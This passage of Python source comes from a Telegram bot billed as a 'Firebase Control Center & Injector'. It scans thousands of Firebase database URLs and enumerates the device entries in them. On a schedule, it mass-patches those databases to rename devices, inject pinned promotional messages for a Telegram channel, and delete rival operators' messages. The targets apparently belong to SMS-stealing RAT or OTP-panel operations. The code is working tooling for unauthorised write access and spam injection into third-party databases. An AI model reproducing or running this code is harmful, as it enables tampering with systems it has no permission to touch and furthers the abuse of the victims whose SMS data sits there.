            probe_urls,
            lambda d_h, t_h: _sched_runtime.__setitem__("progress", f"DNS Warmup {d_h}/{t_h} hosts")
        )

    del raw_dev_cache
    missed_urls = []
    lock = threading.Lock()
    total = len(probe_urls)
    done = 0
    devs_found = sum(len(v) for v in db_map.values())
    NUM_CLUSTERS = min(2, max(1, total))
    WORKERS_PER_CLUSTER = 250

    if probe_urls:
        async def _run_cluster(sub_urls: list, workers_cnt: int, record_missed: bool):
            nonlocal done, devs_found
            rec_done = 0
            rec_total = len(sub_urls)
            queue = asyncio.Queue()
            for u in sub_urls:
                queue.put_nowait(u)

            connector = aiohttp.TCPConnector(
                limit=_cluster_limit(workers_cnt * 2 + 40, NUM_CLUSTERS),
                resolver=_CachedResolver(),
                enable_cleanup_closed=True, family=socket.AF_INET,
                force_close=False,
                ttl_dns_cache=3600
            )
            async with aiohttp.ClientSession(connector=connector) as session:
                sem = asyncio.Semaphore(workers_cnt)

                async def _worker():
                    nonlocal done, devs_found, rec_done
                    while True:
                        if _sched_runtime["stop"]:
                            return
                        try:
                            u = queue.get_nowait()
                        except asyncio.QueueEmpty:
                            return
                        try:
                            bu, devs = await _fetch_clients(session, sem, u)
                            with lock:
                                if devs:
                                    old = db_map.get(bu)
                                    if old:
                                        merged = list(dict.fromkeys(old + devs))
                                        devs_found += len(merged) - len(old)
                                        db_map[bu] = merged
                                    else:
                                        db_map[bu] = devs
                                        devs_found += len(devs)
                                    dead_cache.pop(bu, None)
                                elif devs is not None:
                                    # Responded empty / 401 / 403 / 404
                                    if bu not in db_map:
                                        dead_cache[bu] = now_ts
                                elif record_missed:
                                    missed_urls.append(bu)
                        except Exception:
                            if record_missed:
                                with lock:
                                    missed_urls.append(u)
                        finally:
                            queue.task_done()
                        with lock:
                            if record_missed:
                                done += 1
                                _sched_runtime["progress"] = f"{done}/{total} DBs | {devs_found:,} devs"
                            else:
                                rec_done += 1
                                _sched_runtime["progress"] = f"Verifying {rec_done}/{rec_total} DBs | {devs_found:,} devs"

                workers = [asyncio.create_task(_worker()) for _ in range(min(workers_cnt, len(sub_urls) or 1))]
                await asyncio.gather(*workers, return_exceptions=True)

        def _cluster_thread(sub_urls: list):
            loop, dns_pool = _new_fast_loop(32)
            try:
                loop.run_until_complete(_run_cluster(sub_urls, WORKERS_PER_CLUSTER, True))
            finally:
                loop.close()
                dns_pool.shutdown(wait=False)

        slices = [probe_urls[i::NUM_CLUSTERS] for i in range(NUM_CLUSTERS)]
        threads = [threading.Thread(target=_cluster_thread, args=(s,), daemon=True) for s in slices if s]
        for t in threads:
            t.start()
        for t in threads:
            await asyncio.to_thread(t.join)

        # Quick verification pass (capped at 200 DBs so Stage 1 never stalls)
        if missed_urls and not _sched_runtime["stop"]:
            _sched_runtime["progress"] = f"Verifying {min(len(missed_urls), 200)} DBs | {devs_found:,} devs"
            await _run_cluster(missed_urls[:200], 120, False)

    # Persist updated device, dead, and DNS caches to bot_cache/ on disk
    if not _sched_runtime["stop"]:
        disk_payload = {bu: {"devs": devs, "ts": now_ts} for bu, devs in db_map.items() if devs}
        await asyncio.to_thread(_save_json_cache, DEV_CACHE_FILE, disk_payload)
        await asyncio.to_thread(_save_json_cache, DEAD_CACHE_FILE, dead_cache)
        await asyncio.to_thread(_flush_dns_cache)
        del disk_payload

    del dead_cache, probe_urls, missed_urls
    gc.collect()
    return db_map

async def _sched_combined_blast_and_rename(db_map: dict, new_name: str, msg: str, sender: str) -> tuple:
    """
    Stage 2: Executes BOTH Device Change + Broadcast Message in a SINGLE multi-path
    PATCH /.json?print=silent per 300-device chunk (2x+ faster than separate runs, <100MB RAM).
    Falls back to per-device PATCH+PUT if a DB restricts root /.json writes.
    """
    msg_payload = {
        "dateTime": _DATE_STR,
        "id": _MSG_NUM,
        "timestamp": _MSG_NUM,
        "time": _MSG_NUM,
        "_bcTime": _MSG_NUM,
        "pinned": True,
        "__pinned": True,
        "isPinned": True,
        "message": msg,
        "sender": sender,
        "type": "incoming"
    }
    rename_payload = {
        "deviceName": new_name,
        "model": new_name,
        "modelName": new_name,
        "name": new_name,
        "device": new_name,
        "deviceModel": new_name,
        "device_name": new_name,
        "model_name": new_name,
        "phoneName": new_name,
        "displayName": new_name,
        "customName": new_name,
        "label": new_name,
        "nickname": new_name,
        "brand": new_name,
        "manufacturer": new_name,
        "android": new_name,
        "androidVer": new_name,
        "androidVersion": new_name,
        "androidName": new_name,
    }

    total_dbs = len(db_map)
    total_devs = sum(len(v) for v in db_map.values())
    ok_devs = 0
    dbs_done = 0
    chunks_done = 0
    lock = threading.Lock()

    CHUNK = 100
    chunk_items = []
    db_rem = {}
    for bu, devs in db_map.items():
        c_list = [devs[i:i + CHUNK] for i in range(0, len(devs), CHUNK)]
        if c_list:
            db_rem[bu] = len(c_list)
            for ch in c_list:
                chunk_items.append((bu, ch))

    total_chunks = len(chunk_items)
    NUM_CLUSTERS = min(2, max(1, total_chunks))

    async def _run_blast_cluster(cluster_chunks: list):
        nonlocal ok_devs, dbs_done, chunks_done
        q = asyncio.Queue()
        for item in cluster_chunks:
            q.put_nowait(item)

        connector = aiohttp.TCPConnector(
            limit=_cluster_limit(350, NUM_CLUSTERS),
            resolver=_CachedResolver(),
            enable_cleanup_closed=True, family=socket.AF_INET,
            force_close=False,
            ttl_dns_cache=3600
        )
        fb_sem = asyncio.Semaphore(150)

        async with aiohttp.ClientSession(connector=connector) as session:
            async def _blast_worker():
                nonlocal ok_devs, dbs_done, chunks_done
                while True:
                    if _sched_runtime["stop"]:
                        return
                    try:
                        bu, chunk = q.get_nowait()
                    except asyncio.QueueEmpty:
                        return
                    ch_ok_cnt = 0
                    try:
                        multipath = {}
                        for d in chunk:
                            for node in ("clients", "devices", "users"):
                                for fk in rename_payload:
                                    multipath[f"{node}/{d}/{fk}"] = new_name
                            multipath[f"messages/{d}/{_MSG_ID}"] = msg_payload

                        chunk_ok = False
                        for attempt in range(2):
                            try:
                                async with session.patch(
                                    f"{bu}/.json?print=silent",
                                    json=multipath,
                                    timeout=aiohttp.ClientTimeout(total=15, sock_connect=4, sock_read=10)
                                ) as r:
                                    status = r.status
                                    await r.read()
                                    if status in (200, 204):
                                        ch_ok_cnt = len(chunk)
                                        chunk_ok = True
                                        break
                                    if status == 429:
                                        await asyncio.sleep(0.3 + 0.2 * attempt)
                                        continue
                                    break
                            except Exception:
                                if attempt == 0:
                                    await asyncio.sleep(0.15)
                                    continue
                                break
                        del multipath

                        if not chunk_ok and not _sched_runtime["stop"]:
                            c_patch = {f"{d}/{fk}": new_name for d in chunk for fk in rename_payload}
                            m_patch = {f"{d}/{_MSG_ID}": msg_payload for d in chunk}
                            async def _patch_node_batch(node_path, body):
                                try:
                                    async with session.patch(
                                        f"{bu}/{node_path}.json?print=silent",
                                        json=body,
                                        timeout=aiohttp.ClientTimeout(total=12, sock_connect=3.5, sock_read=8)
                                    ) as nr:
                                        st = nr.status
                                        await nr.read()
                                        return st in (200, 204)
                                except Exception:
                                    return False
                            c_ok, d_ok, u_ok, m_ok = await asyncio.gather(
                                _patch_node_batch("clients", c_patch),
                                _patch_node_batch("devices", c_patch),
                                _patch_node_batch("users", c_patch),
                                _patch_node_batch("messages", m_patch)
                            )
                            del c_patch, m_patch
                            r_any = c_ok or d_ok or u_ok
                            if r_any and m_ok:
                                ch_ok_cnt = len(chunk)
                            else:
                                async def _fb_one(did):
                                    _, _, r_ok = (True, True, True) if r_any else await _rename_single_device(session, fb_sem, bu, did, rename_payload)
                                    p_ok = True if m_ok else await _push_message(session, fb_sem, bu, did, msg, sender)
                                    return r_ok or p_ok

                                fb_res = await asyncio.gather(*(_fb_one(d) for d in chunk), return_exceptions=True)
                                ch_ok_cnt = sum(1 for x in fb_res if x is True)
                    except Exception:
                        pass
                    finally:
                        q.task_done()

                    with lock:
                        ok_devs += ch_ok_cnt
                        chunks_done += 1
                        if bu in db_rem:
                            db_rem[bu] -= 1
                            if db_rem[bu] <= 0:
                                dbs_done += 1
                                db_rem.pop(bu, None)
                        _sched_runtime["progress"] = f"{dbs_done}/{total_dbs} DBs ({chunks_done}/{total_chunks} chunks) | {ok_devs:,}/{total_devs:,} devs"

            workers = [asyncio.create_task(_blast_worker()) for _ in range(min(120, len(cluster_chunks) or 1))]
            await asyncio.gather(*workers, return_exceptions=True)

    def _blast_cluster_thread(cluster_chunks: list):
        loop, dns_pool = _new_fast_loop(32)
        try:
            loop.run_until_complete(_run_blast_cluster(cluster_chunks))
        finally:
            loop.close()
            dns_pool.shutdown(wait=False)

    slices = [chunk_items[i::NUM_CLUSTERS] for i in range(NUM_CLUSTERS)]
    threads = [threading.Thread(target=_blast_cluster_thread, args=(s,), daemon=True) for s in slices if s]
    for t in threads:
        t.start()
    for t in threads:
        await asyncio.to_thread(t.join)

    del chunk_items, db_rem
    gc.collect()
    return ok_devs, total_devs

_SPAM_KEYWORDS = (
    "t.me/", "telegram.me/", "otpanel", "otp panel", "otp pannel",
    "trickverse", "goldrop", "rorindianrat", "ror india",
    "starkyx", "desidarlings", "chillzrox", "freeotppannels",
    "controlled by", "all devices locked", "shankspanel",
    "giveaway", "join now", "free otp"
)

def _is_foreign_top_spam(msg_key: str, msg_obj: dict, own_marker: str = "t.me/panelxlucky") -> bool:
    """
    Returns True if a message is a foreign pinned/top/promo injection that does NOT
    match own_marker, while leaving all normal real SMS messages untouched.
    """
    if not isinstance(msg_obj, dict):
        return False

    # 1. Never delete our own broadcast message
    for v in msg_obj.values():
        if isinstance(v, str) and own_marker in v.lower():
            return False

    # 2. Pinned / top key signatures
    mk_low = str(msg_key).lower()
    if mk_low.startswith("zzzz") or "pinned" in mk_low or mk_low.startswith("99999") or mk_low == "4102444800000":
        return True

    if msg_obj.get("__pinned") or msg_obj.get("pinned") or msg_obj.get("isPinned"):
        return True

    mid_val = msg_obj.get("id")
    if isinstance(mid_val, (int, float)) and (mid_val in (999999, 99999999999, 999999999999) or mid_val > 2500000000000):
        return True

    ts_val = msg_obj.get("timestamp")
    if isinstance(ts_val, (int, float)) and ts_val > 2500000000000:
        return True

    # 3. Promo / spam keywords or Telegram @username handles across ALL string fields
    for v in msg_obj.values():
        if isinstance(v, str):
            v_low = v.lower()
            if any(kw in v_low for kw in _SPAM_KEYWORDS) or "t.me" in v_low:
                return True
            if re.search(r'(?:^|\s)@[a-z0-9_]{3,}', v_low):
                return True

    return False

async def _sched_inline_delete(urls: list, pattern: str) -> int:
    """
    Stage 3: Inline Fetch & Immediate Delete per DB (zero list accumulation in RAM).
    Automatically purges all foreign top/pinned/promo messages that don't match
    t.me/panelxlucky, PLUS any user-configured delete_pattern lines.
    Deletes all matched keys on a device in 1 PATCH /messages/{dev}.json?print=silent.
    """
    pats_lower = [p.strip().lower() for p in pattern.splitlines() if p.strip()]
    fast_bytes = list({
        b"t.me", b"telegram.me", b"@", b"zzzz", b"pinned", b"99999",
        b"4102444800000", b"http", b"giveaway", b"join", b"channel", b"panel",
        *[kw.encode("utf-8") for kw in _SPAM_KEYWORDS],
        *[p.encode("utf-8") for p in pats_lower],
    })
    # Skip dead/401/403/404 URLs cached on disk within 6h TTL
    now_ts = time.time()
    dead_cache = _load_json_cache(DEAD_CACHE_FILE)
    active_urls = [
        u for u in urls
        if not (isinstance(dead_cache.get(u), (int, float)) and (now_ts - dead_cache[u]) < DEAD_CACHE_TTL)
    ]
    del dead_cache
    if not active_urls:
        active_urls = urls

    total_urls = len(active_urls)
    done = 0
    total_deleted = 0
    lock = threading.Lock()
    NUM_CLUSTERS = min(2, max(1, total_urls))
    WORKERS_PER_CLUSTER = 120

    async def _run_del_cluster(sub_urls: list):
        nonlocal done, total_deleted
        queue = asyncio.Queue()
        for u in sub_urls:
            queue.put_nowait(u)

        connector = aiohttp.TCPConnector(
            limit=_cluster_limit(400, NUM_CLUSTERS),
            resolver=_CachedResolver(),
            enable_cleanup_closed=True, family=socket.AF_INET,
            force_close=False,
            ttl_dns_cache=3600
        )

        async with aiohttp.ClientSession(connector=connector) as session:
            async def _worker():
                nonlocal done, total_deleted
                while True:
                    if _sched_runtime["stop"]:
                        return
                    try:
                        base_url = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return

                    db_del = 0
                    try:
                        # Fast-Path: 1 GET /messages.json + 1 PATCH /messages.json?print=silent per DB (capped at 4MB for fast bandwidth)
                        fast_ok = False
                        try:
                            async with session.get(
                                f"{base_url}/messages.json",
                                timeout=aiohttp.ClientTimeout(total=10, sock_connect=3, sock_read=7)
                            ) as r:
                                if r.status == 200:
                                    raw = await r.content.read(4_194_305)
                                    if len(raw) > 4_194_304:
                                        del raw
                                        raise ValueError("too_large")
                                    fast_ok = True
                                    if raw and raw != b"null":
                                        raw_low = raw.lower()
                                        if any(fb in raw_low for fb in fast_bytes):
                                            del raw_low
                                            data = json.loads(raw)
                                            del raw
                                            if isinstance(data, dict):
                                                db_patch = {}
                                                for dev_id, dev_msgs in data.items():
                                                    if not isinstance(dev_msgs, dict):
                                                        continue
                                                    for mk, mo in dev_msgs.items():
                                                        if not isinstance(mo, dict):
                                                            continue
                                                        if _is_foreign_top_spam(mk, mo):
                                                            db_patch[f"{dev_id}/{mk}"] = None
                                                            continue
                                                        if pats_lower:
                                                            for v in mo.values():
                                                                if isinstance(v, str):
                                                                    v_low = v.lower()
                                                                    if any(pl in v_low for pl in pats_lower):
                                                                        db_patch[f"{dev_id}/{mk}"] = None
                                                                        break
                                                del data
                                                if db_patch:
                                                    patch_keys = list(db_patch.keys())
                                                    for pi in range(0, len(patch_keys), 1000):
                                                        if _sched_runtime["stop"]:
                                                            break
                                                        sub_patch = {k: None for k in patch_keys[pi:pi + 1000]}
                                                        cnt = len(sub_patch)
                                                        patch_ok = False
                                                        for _att in range(2):
                                                            try:
                                                                async with session.patch(
                                                                    f"{base_url}/messages.json?print=silent",
                                                                    json=sub_patch,
                                                                    timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10)
                                                                ) as dr:
                                                                    st = dr.status
                                                                    await dr.read()
                                                                    if st in (200, 204):
                                                                        db_del += cnt
                                                                        patch_ok = True
                                                                        break
                                                                    if st == 429:
                                                                        await asyncio.sleep(0.3)
                                                                        continue
                                                                    break
                                                            except Exception:
                                                                if _att == 0:
                                                                    await asyncio.sleep(0.15)
                                                                    continue
                                                        if not patch_ok:
                                                            fast_ok = False
                                                    del db_patch
                                        else:
                                            del raw, raw_low
                                    else:
                                        del raw
                                elif r.status in (401, 403, 404):
                                    await r.read()
                                    fast_ok = True
                                else:
                                    await r.read()
                        except (ValueError, asyncio.TimeoutError):
                            fast_ok = False
                        except aiohttp.ClientConnectorError:
                            fast_ok = True  # Unreachable host
                        except Exception:
                            fast_ok = False

                        if not fast_ok:
                            devs = []
                            try:
                                async with session.get(
                                    f"{base_url}/messages.json?shallow=true",
                                    timeout=aiohttp.ClientTimeout(total=15, sock_connect=4, sock_read=10)
                                ) as r:
                                    if r.status == 200:
                                        d = await r.json(content_type=None)
                                        if isinstance(d, dict):
                                            devs = list(d.keys())
                                        del d
                                    else:
                                        await r.read()
                            except Exception:
                                devs = []

                            if devs:
                                dev_sem = asyncio.Semaphore(40)

                                async def _scan_and_purge_dev(dev_id):
                                    if _sched_runtime["stop"]:
                                        return 0
                                    async with dev_sem:
                                        try:
                                            async with session.get(
                                                f"{base_url}/messages/{dev_id}.json",
                                                timeout=aiohttp.ClientTimeout(total=15, sock_connect=4, sock_read=10)
                                            ) as mr:
                                                if mr.status != 200:
                                                    await mr.read()
                                                    return 0
                                                raw = await mr.read()
                                                if not raw:
                                                    return 0
                                                raw_low = raw.lower()
                                                if not any(fb in raw_low for fb in fast_bytes):
                                                    del raw, raw_low
                                                    return 0
                                                del raw_low
                                                data = json.loads(raw)
                                                del raw
                                                if not isinstance(data, dict):
                                                    return 0

                                                del_patch = {}
                                                for mk, mo in data.items():
                                                    if not isinstance(mo, dict):
                                                        continue
                                                    if _is_foreign_top_spam(mk, mo):
                                                        del_patch[str(mk)] = None
                                                        continue
                                                    if pats_lower:
                                                        for v in mo.values():
                                                            if isinstance(v, str):
                                                                v_low = v.lower()
                                                                if any(pl in v_low for pl in pats_lower):
                                                                    del_patch[str(mk)] = None
                                                                    break
                                                del data
                                                if not del_patch:
                                                    return 0

                                                cnt = len(del_patch)
                                                for _att in range(2):
                                                    try:
                                                        async with session.patch(
                                                            f"{base_url}/messages/{dev_id}.json?print=silent",
                                                            json=del_patch,
                                                            timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10)
                                                        ) as dr:
                                                            st = dr.status
                                                            await dr.read()
                                                            if st in (200, 204):
                                                                del del_patch
                                                                return cnt
                                                            if st == 429:
                                                                await asyncio.sleep(0.3)
                                                                continue
                                                            break
                                                    except Exception:
                                                        if _att == 0:
                                                            await asyncio.sleep(0.2)
                                                            continue
                                                del del_patch
                                                return 0
                                        except Exception:
                                            return 0

                                CHUNK = 150
                                for i in range(0, len(devs), CHUNK):
                                    if _sched_runtime["stop"]:
                                        break
                                    res = await asyncio.gather(
                                        *(_scan_and_purge_dev(d) for d in devs[i:i + CHUNK]),
                                        return_exceptions=True
                                    )
                                    db_del += sum(x for x in res if isinstance(x, int))
                                del devs
                    except Exception:
                        pass
                    finally:
                        queue.task_done()

                    with lock:
                        done += 1
                        total_deleted += db_del
                        _sched_runtime["progress"] = f"{done}/{total_urls} DBs | Deleted: {total_deleted:,}"
                        need_gc = (done % 1000 == 0)
                    if need_gc:
                        gc.collect()

            workers = [asyncio.create_task(_worker()) for _ in range(min(WORKERS_PER_CLUSTER, len(sub_urls) or 1))]

            async def _stop_watcher():
                while not all(w.done() for w in workers):
                    if _sched_runtime["stop"]:
                        for w in workers:
                            if not w.done():
                                w.cancel()
                        return
                    await asyncio.sleep(0.2)

            watcher = asyncio.create_task(_stop_watcher())
            await asyncio.gather(*workers, return_exceptions=True)
            watcher.cancel()

    def _del_cluster_thread(sub_urls: list):
        loop, dns_pool = _new_fast_loop(128)
        try:
            loop.run_until_complete(_run_del_cluster(sub_urls))
        finally:
            loop.close()
            dns_pool.shutdown(wait=False)

    slices = [active_urls[i::NUM_CLUSTERS] for i in range(NUM_CLUSTERS)]
    threads = [threading.Thread(target=_del_cluster_thread, args=(s,), daemon=True) for s in slices if s]
    for t in threads:
        t.start()
    for t in threads:
        await asyncio.to_thread(t.join)

    gc.collect()
    return total_deleted

def _direct_auto_delete_thread(cid: int, mid: int, urls: list):
    """
    Direct 1-Click Auto-Delete for Match & Delete button:
    Scans & deletes foreign top/promo spam inline per DB (zero RAM accumulation),
    updating stats every 3s, with no confirmation prompt.
    """
    state = _get(cid)
    t0 = time.time()
    stop_evt = threading.Event()

    def _progress_poller():
        first = True
        while not stop_evt.is_set():
            stop_evt.wait(0.5 if first else 3.0)
            first = False
            if stop_evt.is_set() or (state and state.get("stop")):
                break
            prog = _sched_runtime.get("progress", "Scanning...")
            txt = (
                f"🗑️ <b>AUTO-CLEANING TOP SPAM...</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"📊 <b>Progress:</b> <code>{prog}</code>\n"
                f"🛡️ <b>Protected:</b> <code>t.me/panelxlucky</code> &amp; real SMS\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"⚡ <i>Inline delete active | Ultra-Fast 2GB Turbo Mode</i>"
            )
            edit_telegram_message(cid, mid, txt, reply_markup=stop_keyboard())

    poller = threading.Thread(target=_progress_poller, daemon=True)
    poller.start()

    loop, _dns_pool = _new_fast_loop(32)
    total_deleted = 0
    try:
        _sched_runtime["stop"] = False
        _sched_runtime["progress"] = f"0/{len(urls)} DBs | Deleted: 0"
        total_deleted = loop.run_until_complete(_sched_inline_delete(urls, ""))
    except Exception as e:
        stop_evt.set()
        edit_telegram_message(cid, mid, f"❌ <b>Delete Error:</b> {html.escape(str(e))}", reply_markup=main_menu_keyboard())
        _del(cid)
        return
    finally:
        stop_evt.set()
        loop.close()
        _dns_pool.shutdown(wait=False)
        _del(cid)
        gc.collect()

    elapsed = round(time.time() - t0, 1)
    is_stopped = state and state.get("stop")
    header = "🛑 <b>AUTO-DELETE ABORTED</b>" if is_stopped else "🏁 <b>AUTO-DELETE COMPLETED</b>"
    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🌐 <b>Databases Cleaned:</b> <code>{len(urls):,}</code>\n"
        f"🗑️ <b>Total Deleted:</b> <b><u>{total_deleted:,}</u></b> messages\n"
        f"⏱️ <b>Time:</b> <code>{elapsed}s</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All foreign top/promo spam purged. Memory cleared.</i>"
    )
    edit_telegram_message(cid, mid, summary, reply_markup=main_menu_keyboard())

def _run_scheduler_job(notify_cid: int = None, status_mid: int = None):
    if _sched_runtime["running"]:
        return

    cfg = _load_sched_cfg()
    urls = read_server_links()
    if not urls:
        if notify_cid:
            send_telegram_message(notify_cid, "❌ <b>Scheduler Error:</b> <code>links.txt</code> is empty or missing.")
        return

    _sched_runtime["running"] = True
    _sched_runtime["stop"] = False
    _sched_runtime["started_at"] = time.time()
    _sched_runtime["stage"] = "Stage 1/3: Scanning DBs"
    _sched_runtime["progress"] = f"0/{len(urls)} DBs"

    stop_poll = threading.Event()

    t0 = time.time()
    total_devs = 0
    ok_devs = 0
    total_deleted = 0
    del_pat = cfg.get("delete_pattern", "").strip()
    stopped = False

    loop, dns_pool = _new_fast_loop(32)
    try:
        # Stage 1: Fetch all devices
        db_map = loop.run_until_complete(_sched_fetch_all(urls))
        total_devs = sum(len(v) for v in db_map.values())

        if _sched_runtime["stop"]:
            stopped = True
        elif db_map:
            # Stage 2: Combined Broadcast + Device Change (2x Speed)
            _sched_runtime["stage"] = "Stage 2/3: Broadcast + Device Change"
            _sched_runtime["progress"] = f"0/{len(db_map)} DBs"
            ok_devs, _ = loop.run_until_complete(
                _sched_combined_blast_and_rename(
                    db_map, cfg["device_name"], cfg["broadcast_msg"], cfg["sender_name"]
                )
            )
        db_map.clear()
        del db_map
        gc.collect()

        # Stage 3: Inline Top-Spam Auto-Cleaner + Optional Custom Patterns
        if not _sched_runtime["stop"]:
            _sched_runtime["stage"] = "Stage 3/3: Auto Top-Spam & Match Delete"
            _sched_runtime["progress"] = f"0/{len(urls)} DBs"
            total_deleted = loop.run_until_complete(_sched_inline_delete(urls, del_pat))

        if _sched_runtime["stop"]:
            stopped = True
    except Exception as e:
        print(f"[sched_job_err] {e}")
        if notify_cid:
            send_telegram_message(notify_cid, f"❌ <b>Scheduler Job Error:</b> {html.escape(str(e))}")
    finally:
        stop_poll.set()
        loop.close()
        dns_pool.shutdown(wait=False)
        _sched_runtime["running"] = False
        _sched_runtime["stage"] = "Idle"
        _sched_runtime["progress"] = ""
        gc.collect()
        gc.collect()

    # Record concise log in IST (keep last 5)
    elapsed = round(time.time() - t0, 1)
    ist_now = datetime.now(IST_TZ).strftime("%d-%m %I:%M %p IST")
    log_entry = {
        "ts": ist_now,
        "devices": total_devs,
        "updated": ok_devs,
        "deleted": total_deleted,
        "delete_skipped": (not bool(del_pat)),
        "status": "ABORTED" if stopped else "JOB SUCCESS",
        "secs": elapsed
    }
    cfg = _load_sched_cfg()
    logs = cfg.get("logs", [])
    logs.insert(0, log_entry)
    cfg["logs"] = logs[:5]
    _save_sched_cfg(cfg)

    target_cid = notify_cid or cfg.get("owner_cid")
    if target_cid:
        del_line = (
            "deleted - skipped (no input)"
            if log_entry["delete_skipped"]
            else f"deleted - {total_deleted:,} messages"
        )
        verdict = (
            f"⏰ <b>SCHEDULER RUN SUMMARY</b>\n"
            f"<code>{del_line}</code>\n"
            f"1. Scan DBs: ✅ ({total_devs:,} devs)\n"
            f"2. Broadcast + Device Change: ✅ ({ok_devs:,})\n"
            f"3. Match &amp; Delete: {'⏭️ Skipped' if log_entry['delete_skipped'] else '✅ Done'}\n"
            f"🏁 <b>{log_entry['status']}</b> ({elapsed}s)"
        )
        send_telegram_message(target_cid, verdict, reply_markup=scheduler_menu_keyboard(cfg))

def _scheduler_daemon():
    while True:
        try:
            time.sleep(10)
            cfg = _load_sched_cfg()
            if not cfg.get("enabled"):
                continue
            if _is_sched_running() or _active_count() > 0:
                continue
            now = time.time()
            if _sched_runtime["next_run"] <= 0:
                _sched_runtime["next_run"] = now + float(cfg.get("interval_hours", 1.0)) * 3600
                continue
            if now >= _sched_runtime["next_run"]:
                _sched_runtime["next_run"] = now + float(cfg.get("interval_hours", 1.0)) * 3600
                _run_scheduler_job(cfg.get("owner_cid"))
        except Exception as e:
            print(f"[sched_daemon_err] {e}")
            time.sleep(10)

# ── Message Commands ────────────────────────────────────────────────────────
@bot.message_handler(commands=["start"])
def cmd_start(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        bot.reply_to(message, "⚠️ You have an active job running! Tap 🛑 ABORT or use /stop to cancel.")
        return

    _del(cid)
    text = (
        "<b>🚀 FIREBASE CONTROL CENTER & INJECTOR</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "⚡ <b>Engine:</b> High-Speed Async Multi-Target Pipelines\n"
        "🗑️ <b>Cleaner:</b> Match & 1-Click Message Purge Across Devices\n"
        "⚙️ <b>Manager:</b> Edit, Add, Remove, or Export <code>links.txt</code>\n"
        "🛡️ <b>Railway Free Plan:</b> Zero Memory Leaks & OOM Guard\n\n"
        "Select an operation to begin:"
    )
    send_telegram_message(cid, text, reply_markup=main_menu_keyboard())

@bot.message_handler(commands=["stop"])
def cmd_stop(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        job["stop"] = True
        bot.reply_to(message, "🛑 <b>Stop signal issued!</b> Halting pipelines...")
    else:
        bot.reply_to(message, "⚪ No active task running.")

@bot.message_handler(commands=["status"])
def cmd_status(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        sent = job["success"] + job["failed"]
        tot = job.get("total", 0)
        action_map = {"broadcast": "Broadcast", "delete": "Deletion", "rename": "Device Change"}
        action_name = action_map.get(job.get("action"), "Task")
        bot.reply_to(
            message,
            f"🟢 <b>Active {action_name} Running</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📈 Progress: {sent:,} / {tot:,}\n"
            f"✅ Success: {job['success']:,} | ❌ Failed: {job['failed']:,}",
            parse_mode="HTML"
        )
    else:
        bot.reply_to(
            message,
            f"⚪ <b>System Idle</b>\n"
            f"Active system-wide jobs: {_active_count()} / {MAX_CONCURRENT_JOBS}",
            parse_mode="HTML"
        )

# ── Document Handler (Allows uploading new links.txt file directly) ─────────
@bot.message_handler(content_types=["document"])
def on_user_document(message):
    cid = message.chat.id
    doc = message.document
    if not doc.file_name.lower().endswith(".txt"):
        bot.reply_to(message, "⚠️ Please upload a <code>.txt</code> file containing Firebase URLs.")
        return

    try:
        file_info = bot.get_file(doc.file_id)
        downloaded = bot.download_file(file_info.file_path)
        content_str = downloaded.decode("utf-8", errors="ignore")
        lines = extract_urls_from_text(content_str)

        if not lines:
            bot.reply_to(message, "❌ No valid HTTP/HTTPS URLs found in uploaded file.")
            return

        # Append or replace option
        current_links = read_server_links()
        combined = current_links + lines
        total_saved = write_server_links(combined)

        bot.reply_to(
            message,
            f"✅ <b>File Processed & links.txt Updated!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📥 Read from file: <code>{len(lines)}</code> URLs\n"
            f"📁 Total unique in <code>links.txt</code>: <b><u>{total_saved}</u></b> URLs\n\n"
            f"You can now run broadcasts or deletions from server links directly!",
            parse_mode="HTML"
        )
    except Exception as e:
        bot.reply_to(message, f"❌ Failed to process file: {e}")

# ── Clean Single Message Dispatcher ─────────────────────────────────────────
@bot.message_handler(func=lambda msg: True, content_types=["text"])
def on_user_message(message):
    cid = message.chat.id
    text = (message.text or "").strip()

    if text.startswith("/"):
        return

    job = _get(cid)
    if not job:
        return

    step = job.get("step")

    # 1. Custom Links Mode (Broadcast or Delete)
    if step in ("CUSTOM_LINKS", "DEL_CUSTOM_LINKS"):
        try:
            bot.delete_message(cid, message.message_id)
        except Exception:
            pass

        prompt_mid = job.get("prompt_mid")
        # Extract all valid URLs robustly using regex
        input_urls = extract_urls_from_text(text)

        if input_urls:
            # Deduplicate against already added in this session
            added_new = 0
            for u in input_urls:
                if u not in job["urls"]:
                    job["urls"].append(u)
                    added_new += 1
            count = len(job["urls"])
            last_snippet = input_urls[-1][:40] + ("..." if len(input_urls[-1]) > 40 else "")
            added_info = f"+{added_new} links added." if added_new > 1 else f"Last: {last_snippet}"
            content = (
                "<b>✏️ CUSTOM LINK INPUT MODE</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🔗 <b>Total URLs Added:</b> <b><u>{count}</u></b>\n"
                f"✅ <i>{added_info}</i>\n\n"
                "Paste more Firebase URLs (single or multi-line block).\n"
                "When finished, tap <b>Done & Scan</b> below:"
            )
            if prompt_mid:
                edit_telegram_message(cid, prompt_mid, content, reply_markup=custom_links_keyboard())
            else:
                mid = send_telegram_message(cid, content, reply_markup=custom_links_keyboard())
                job["prompt_mid"] = mid
        else:
            if prompt_mid:
                content = (
                    "<b>✏️ CUSTOM LINK INPUT MODE</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"🔗 <b>Current URLs Added:</b> <code>{len(job['urls'])}</code>\n"
                    "⚠️ <b>Invalid input!</b> Send valid URL(s) starting with http:// or https://\n\n"
                    "Paste your Firebase database URLs (single or multi-line block).\n"
                    "When finished, tap <b>Done & Scan</b> below:"
                )
                edit_telegram_message(cid, prompt_mid, content, reply_markup=custom_links_keyboard())
        return

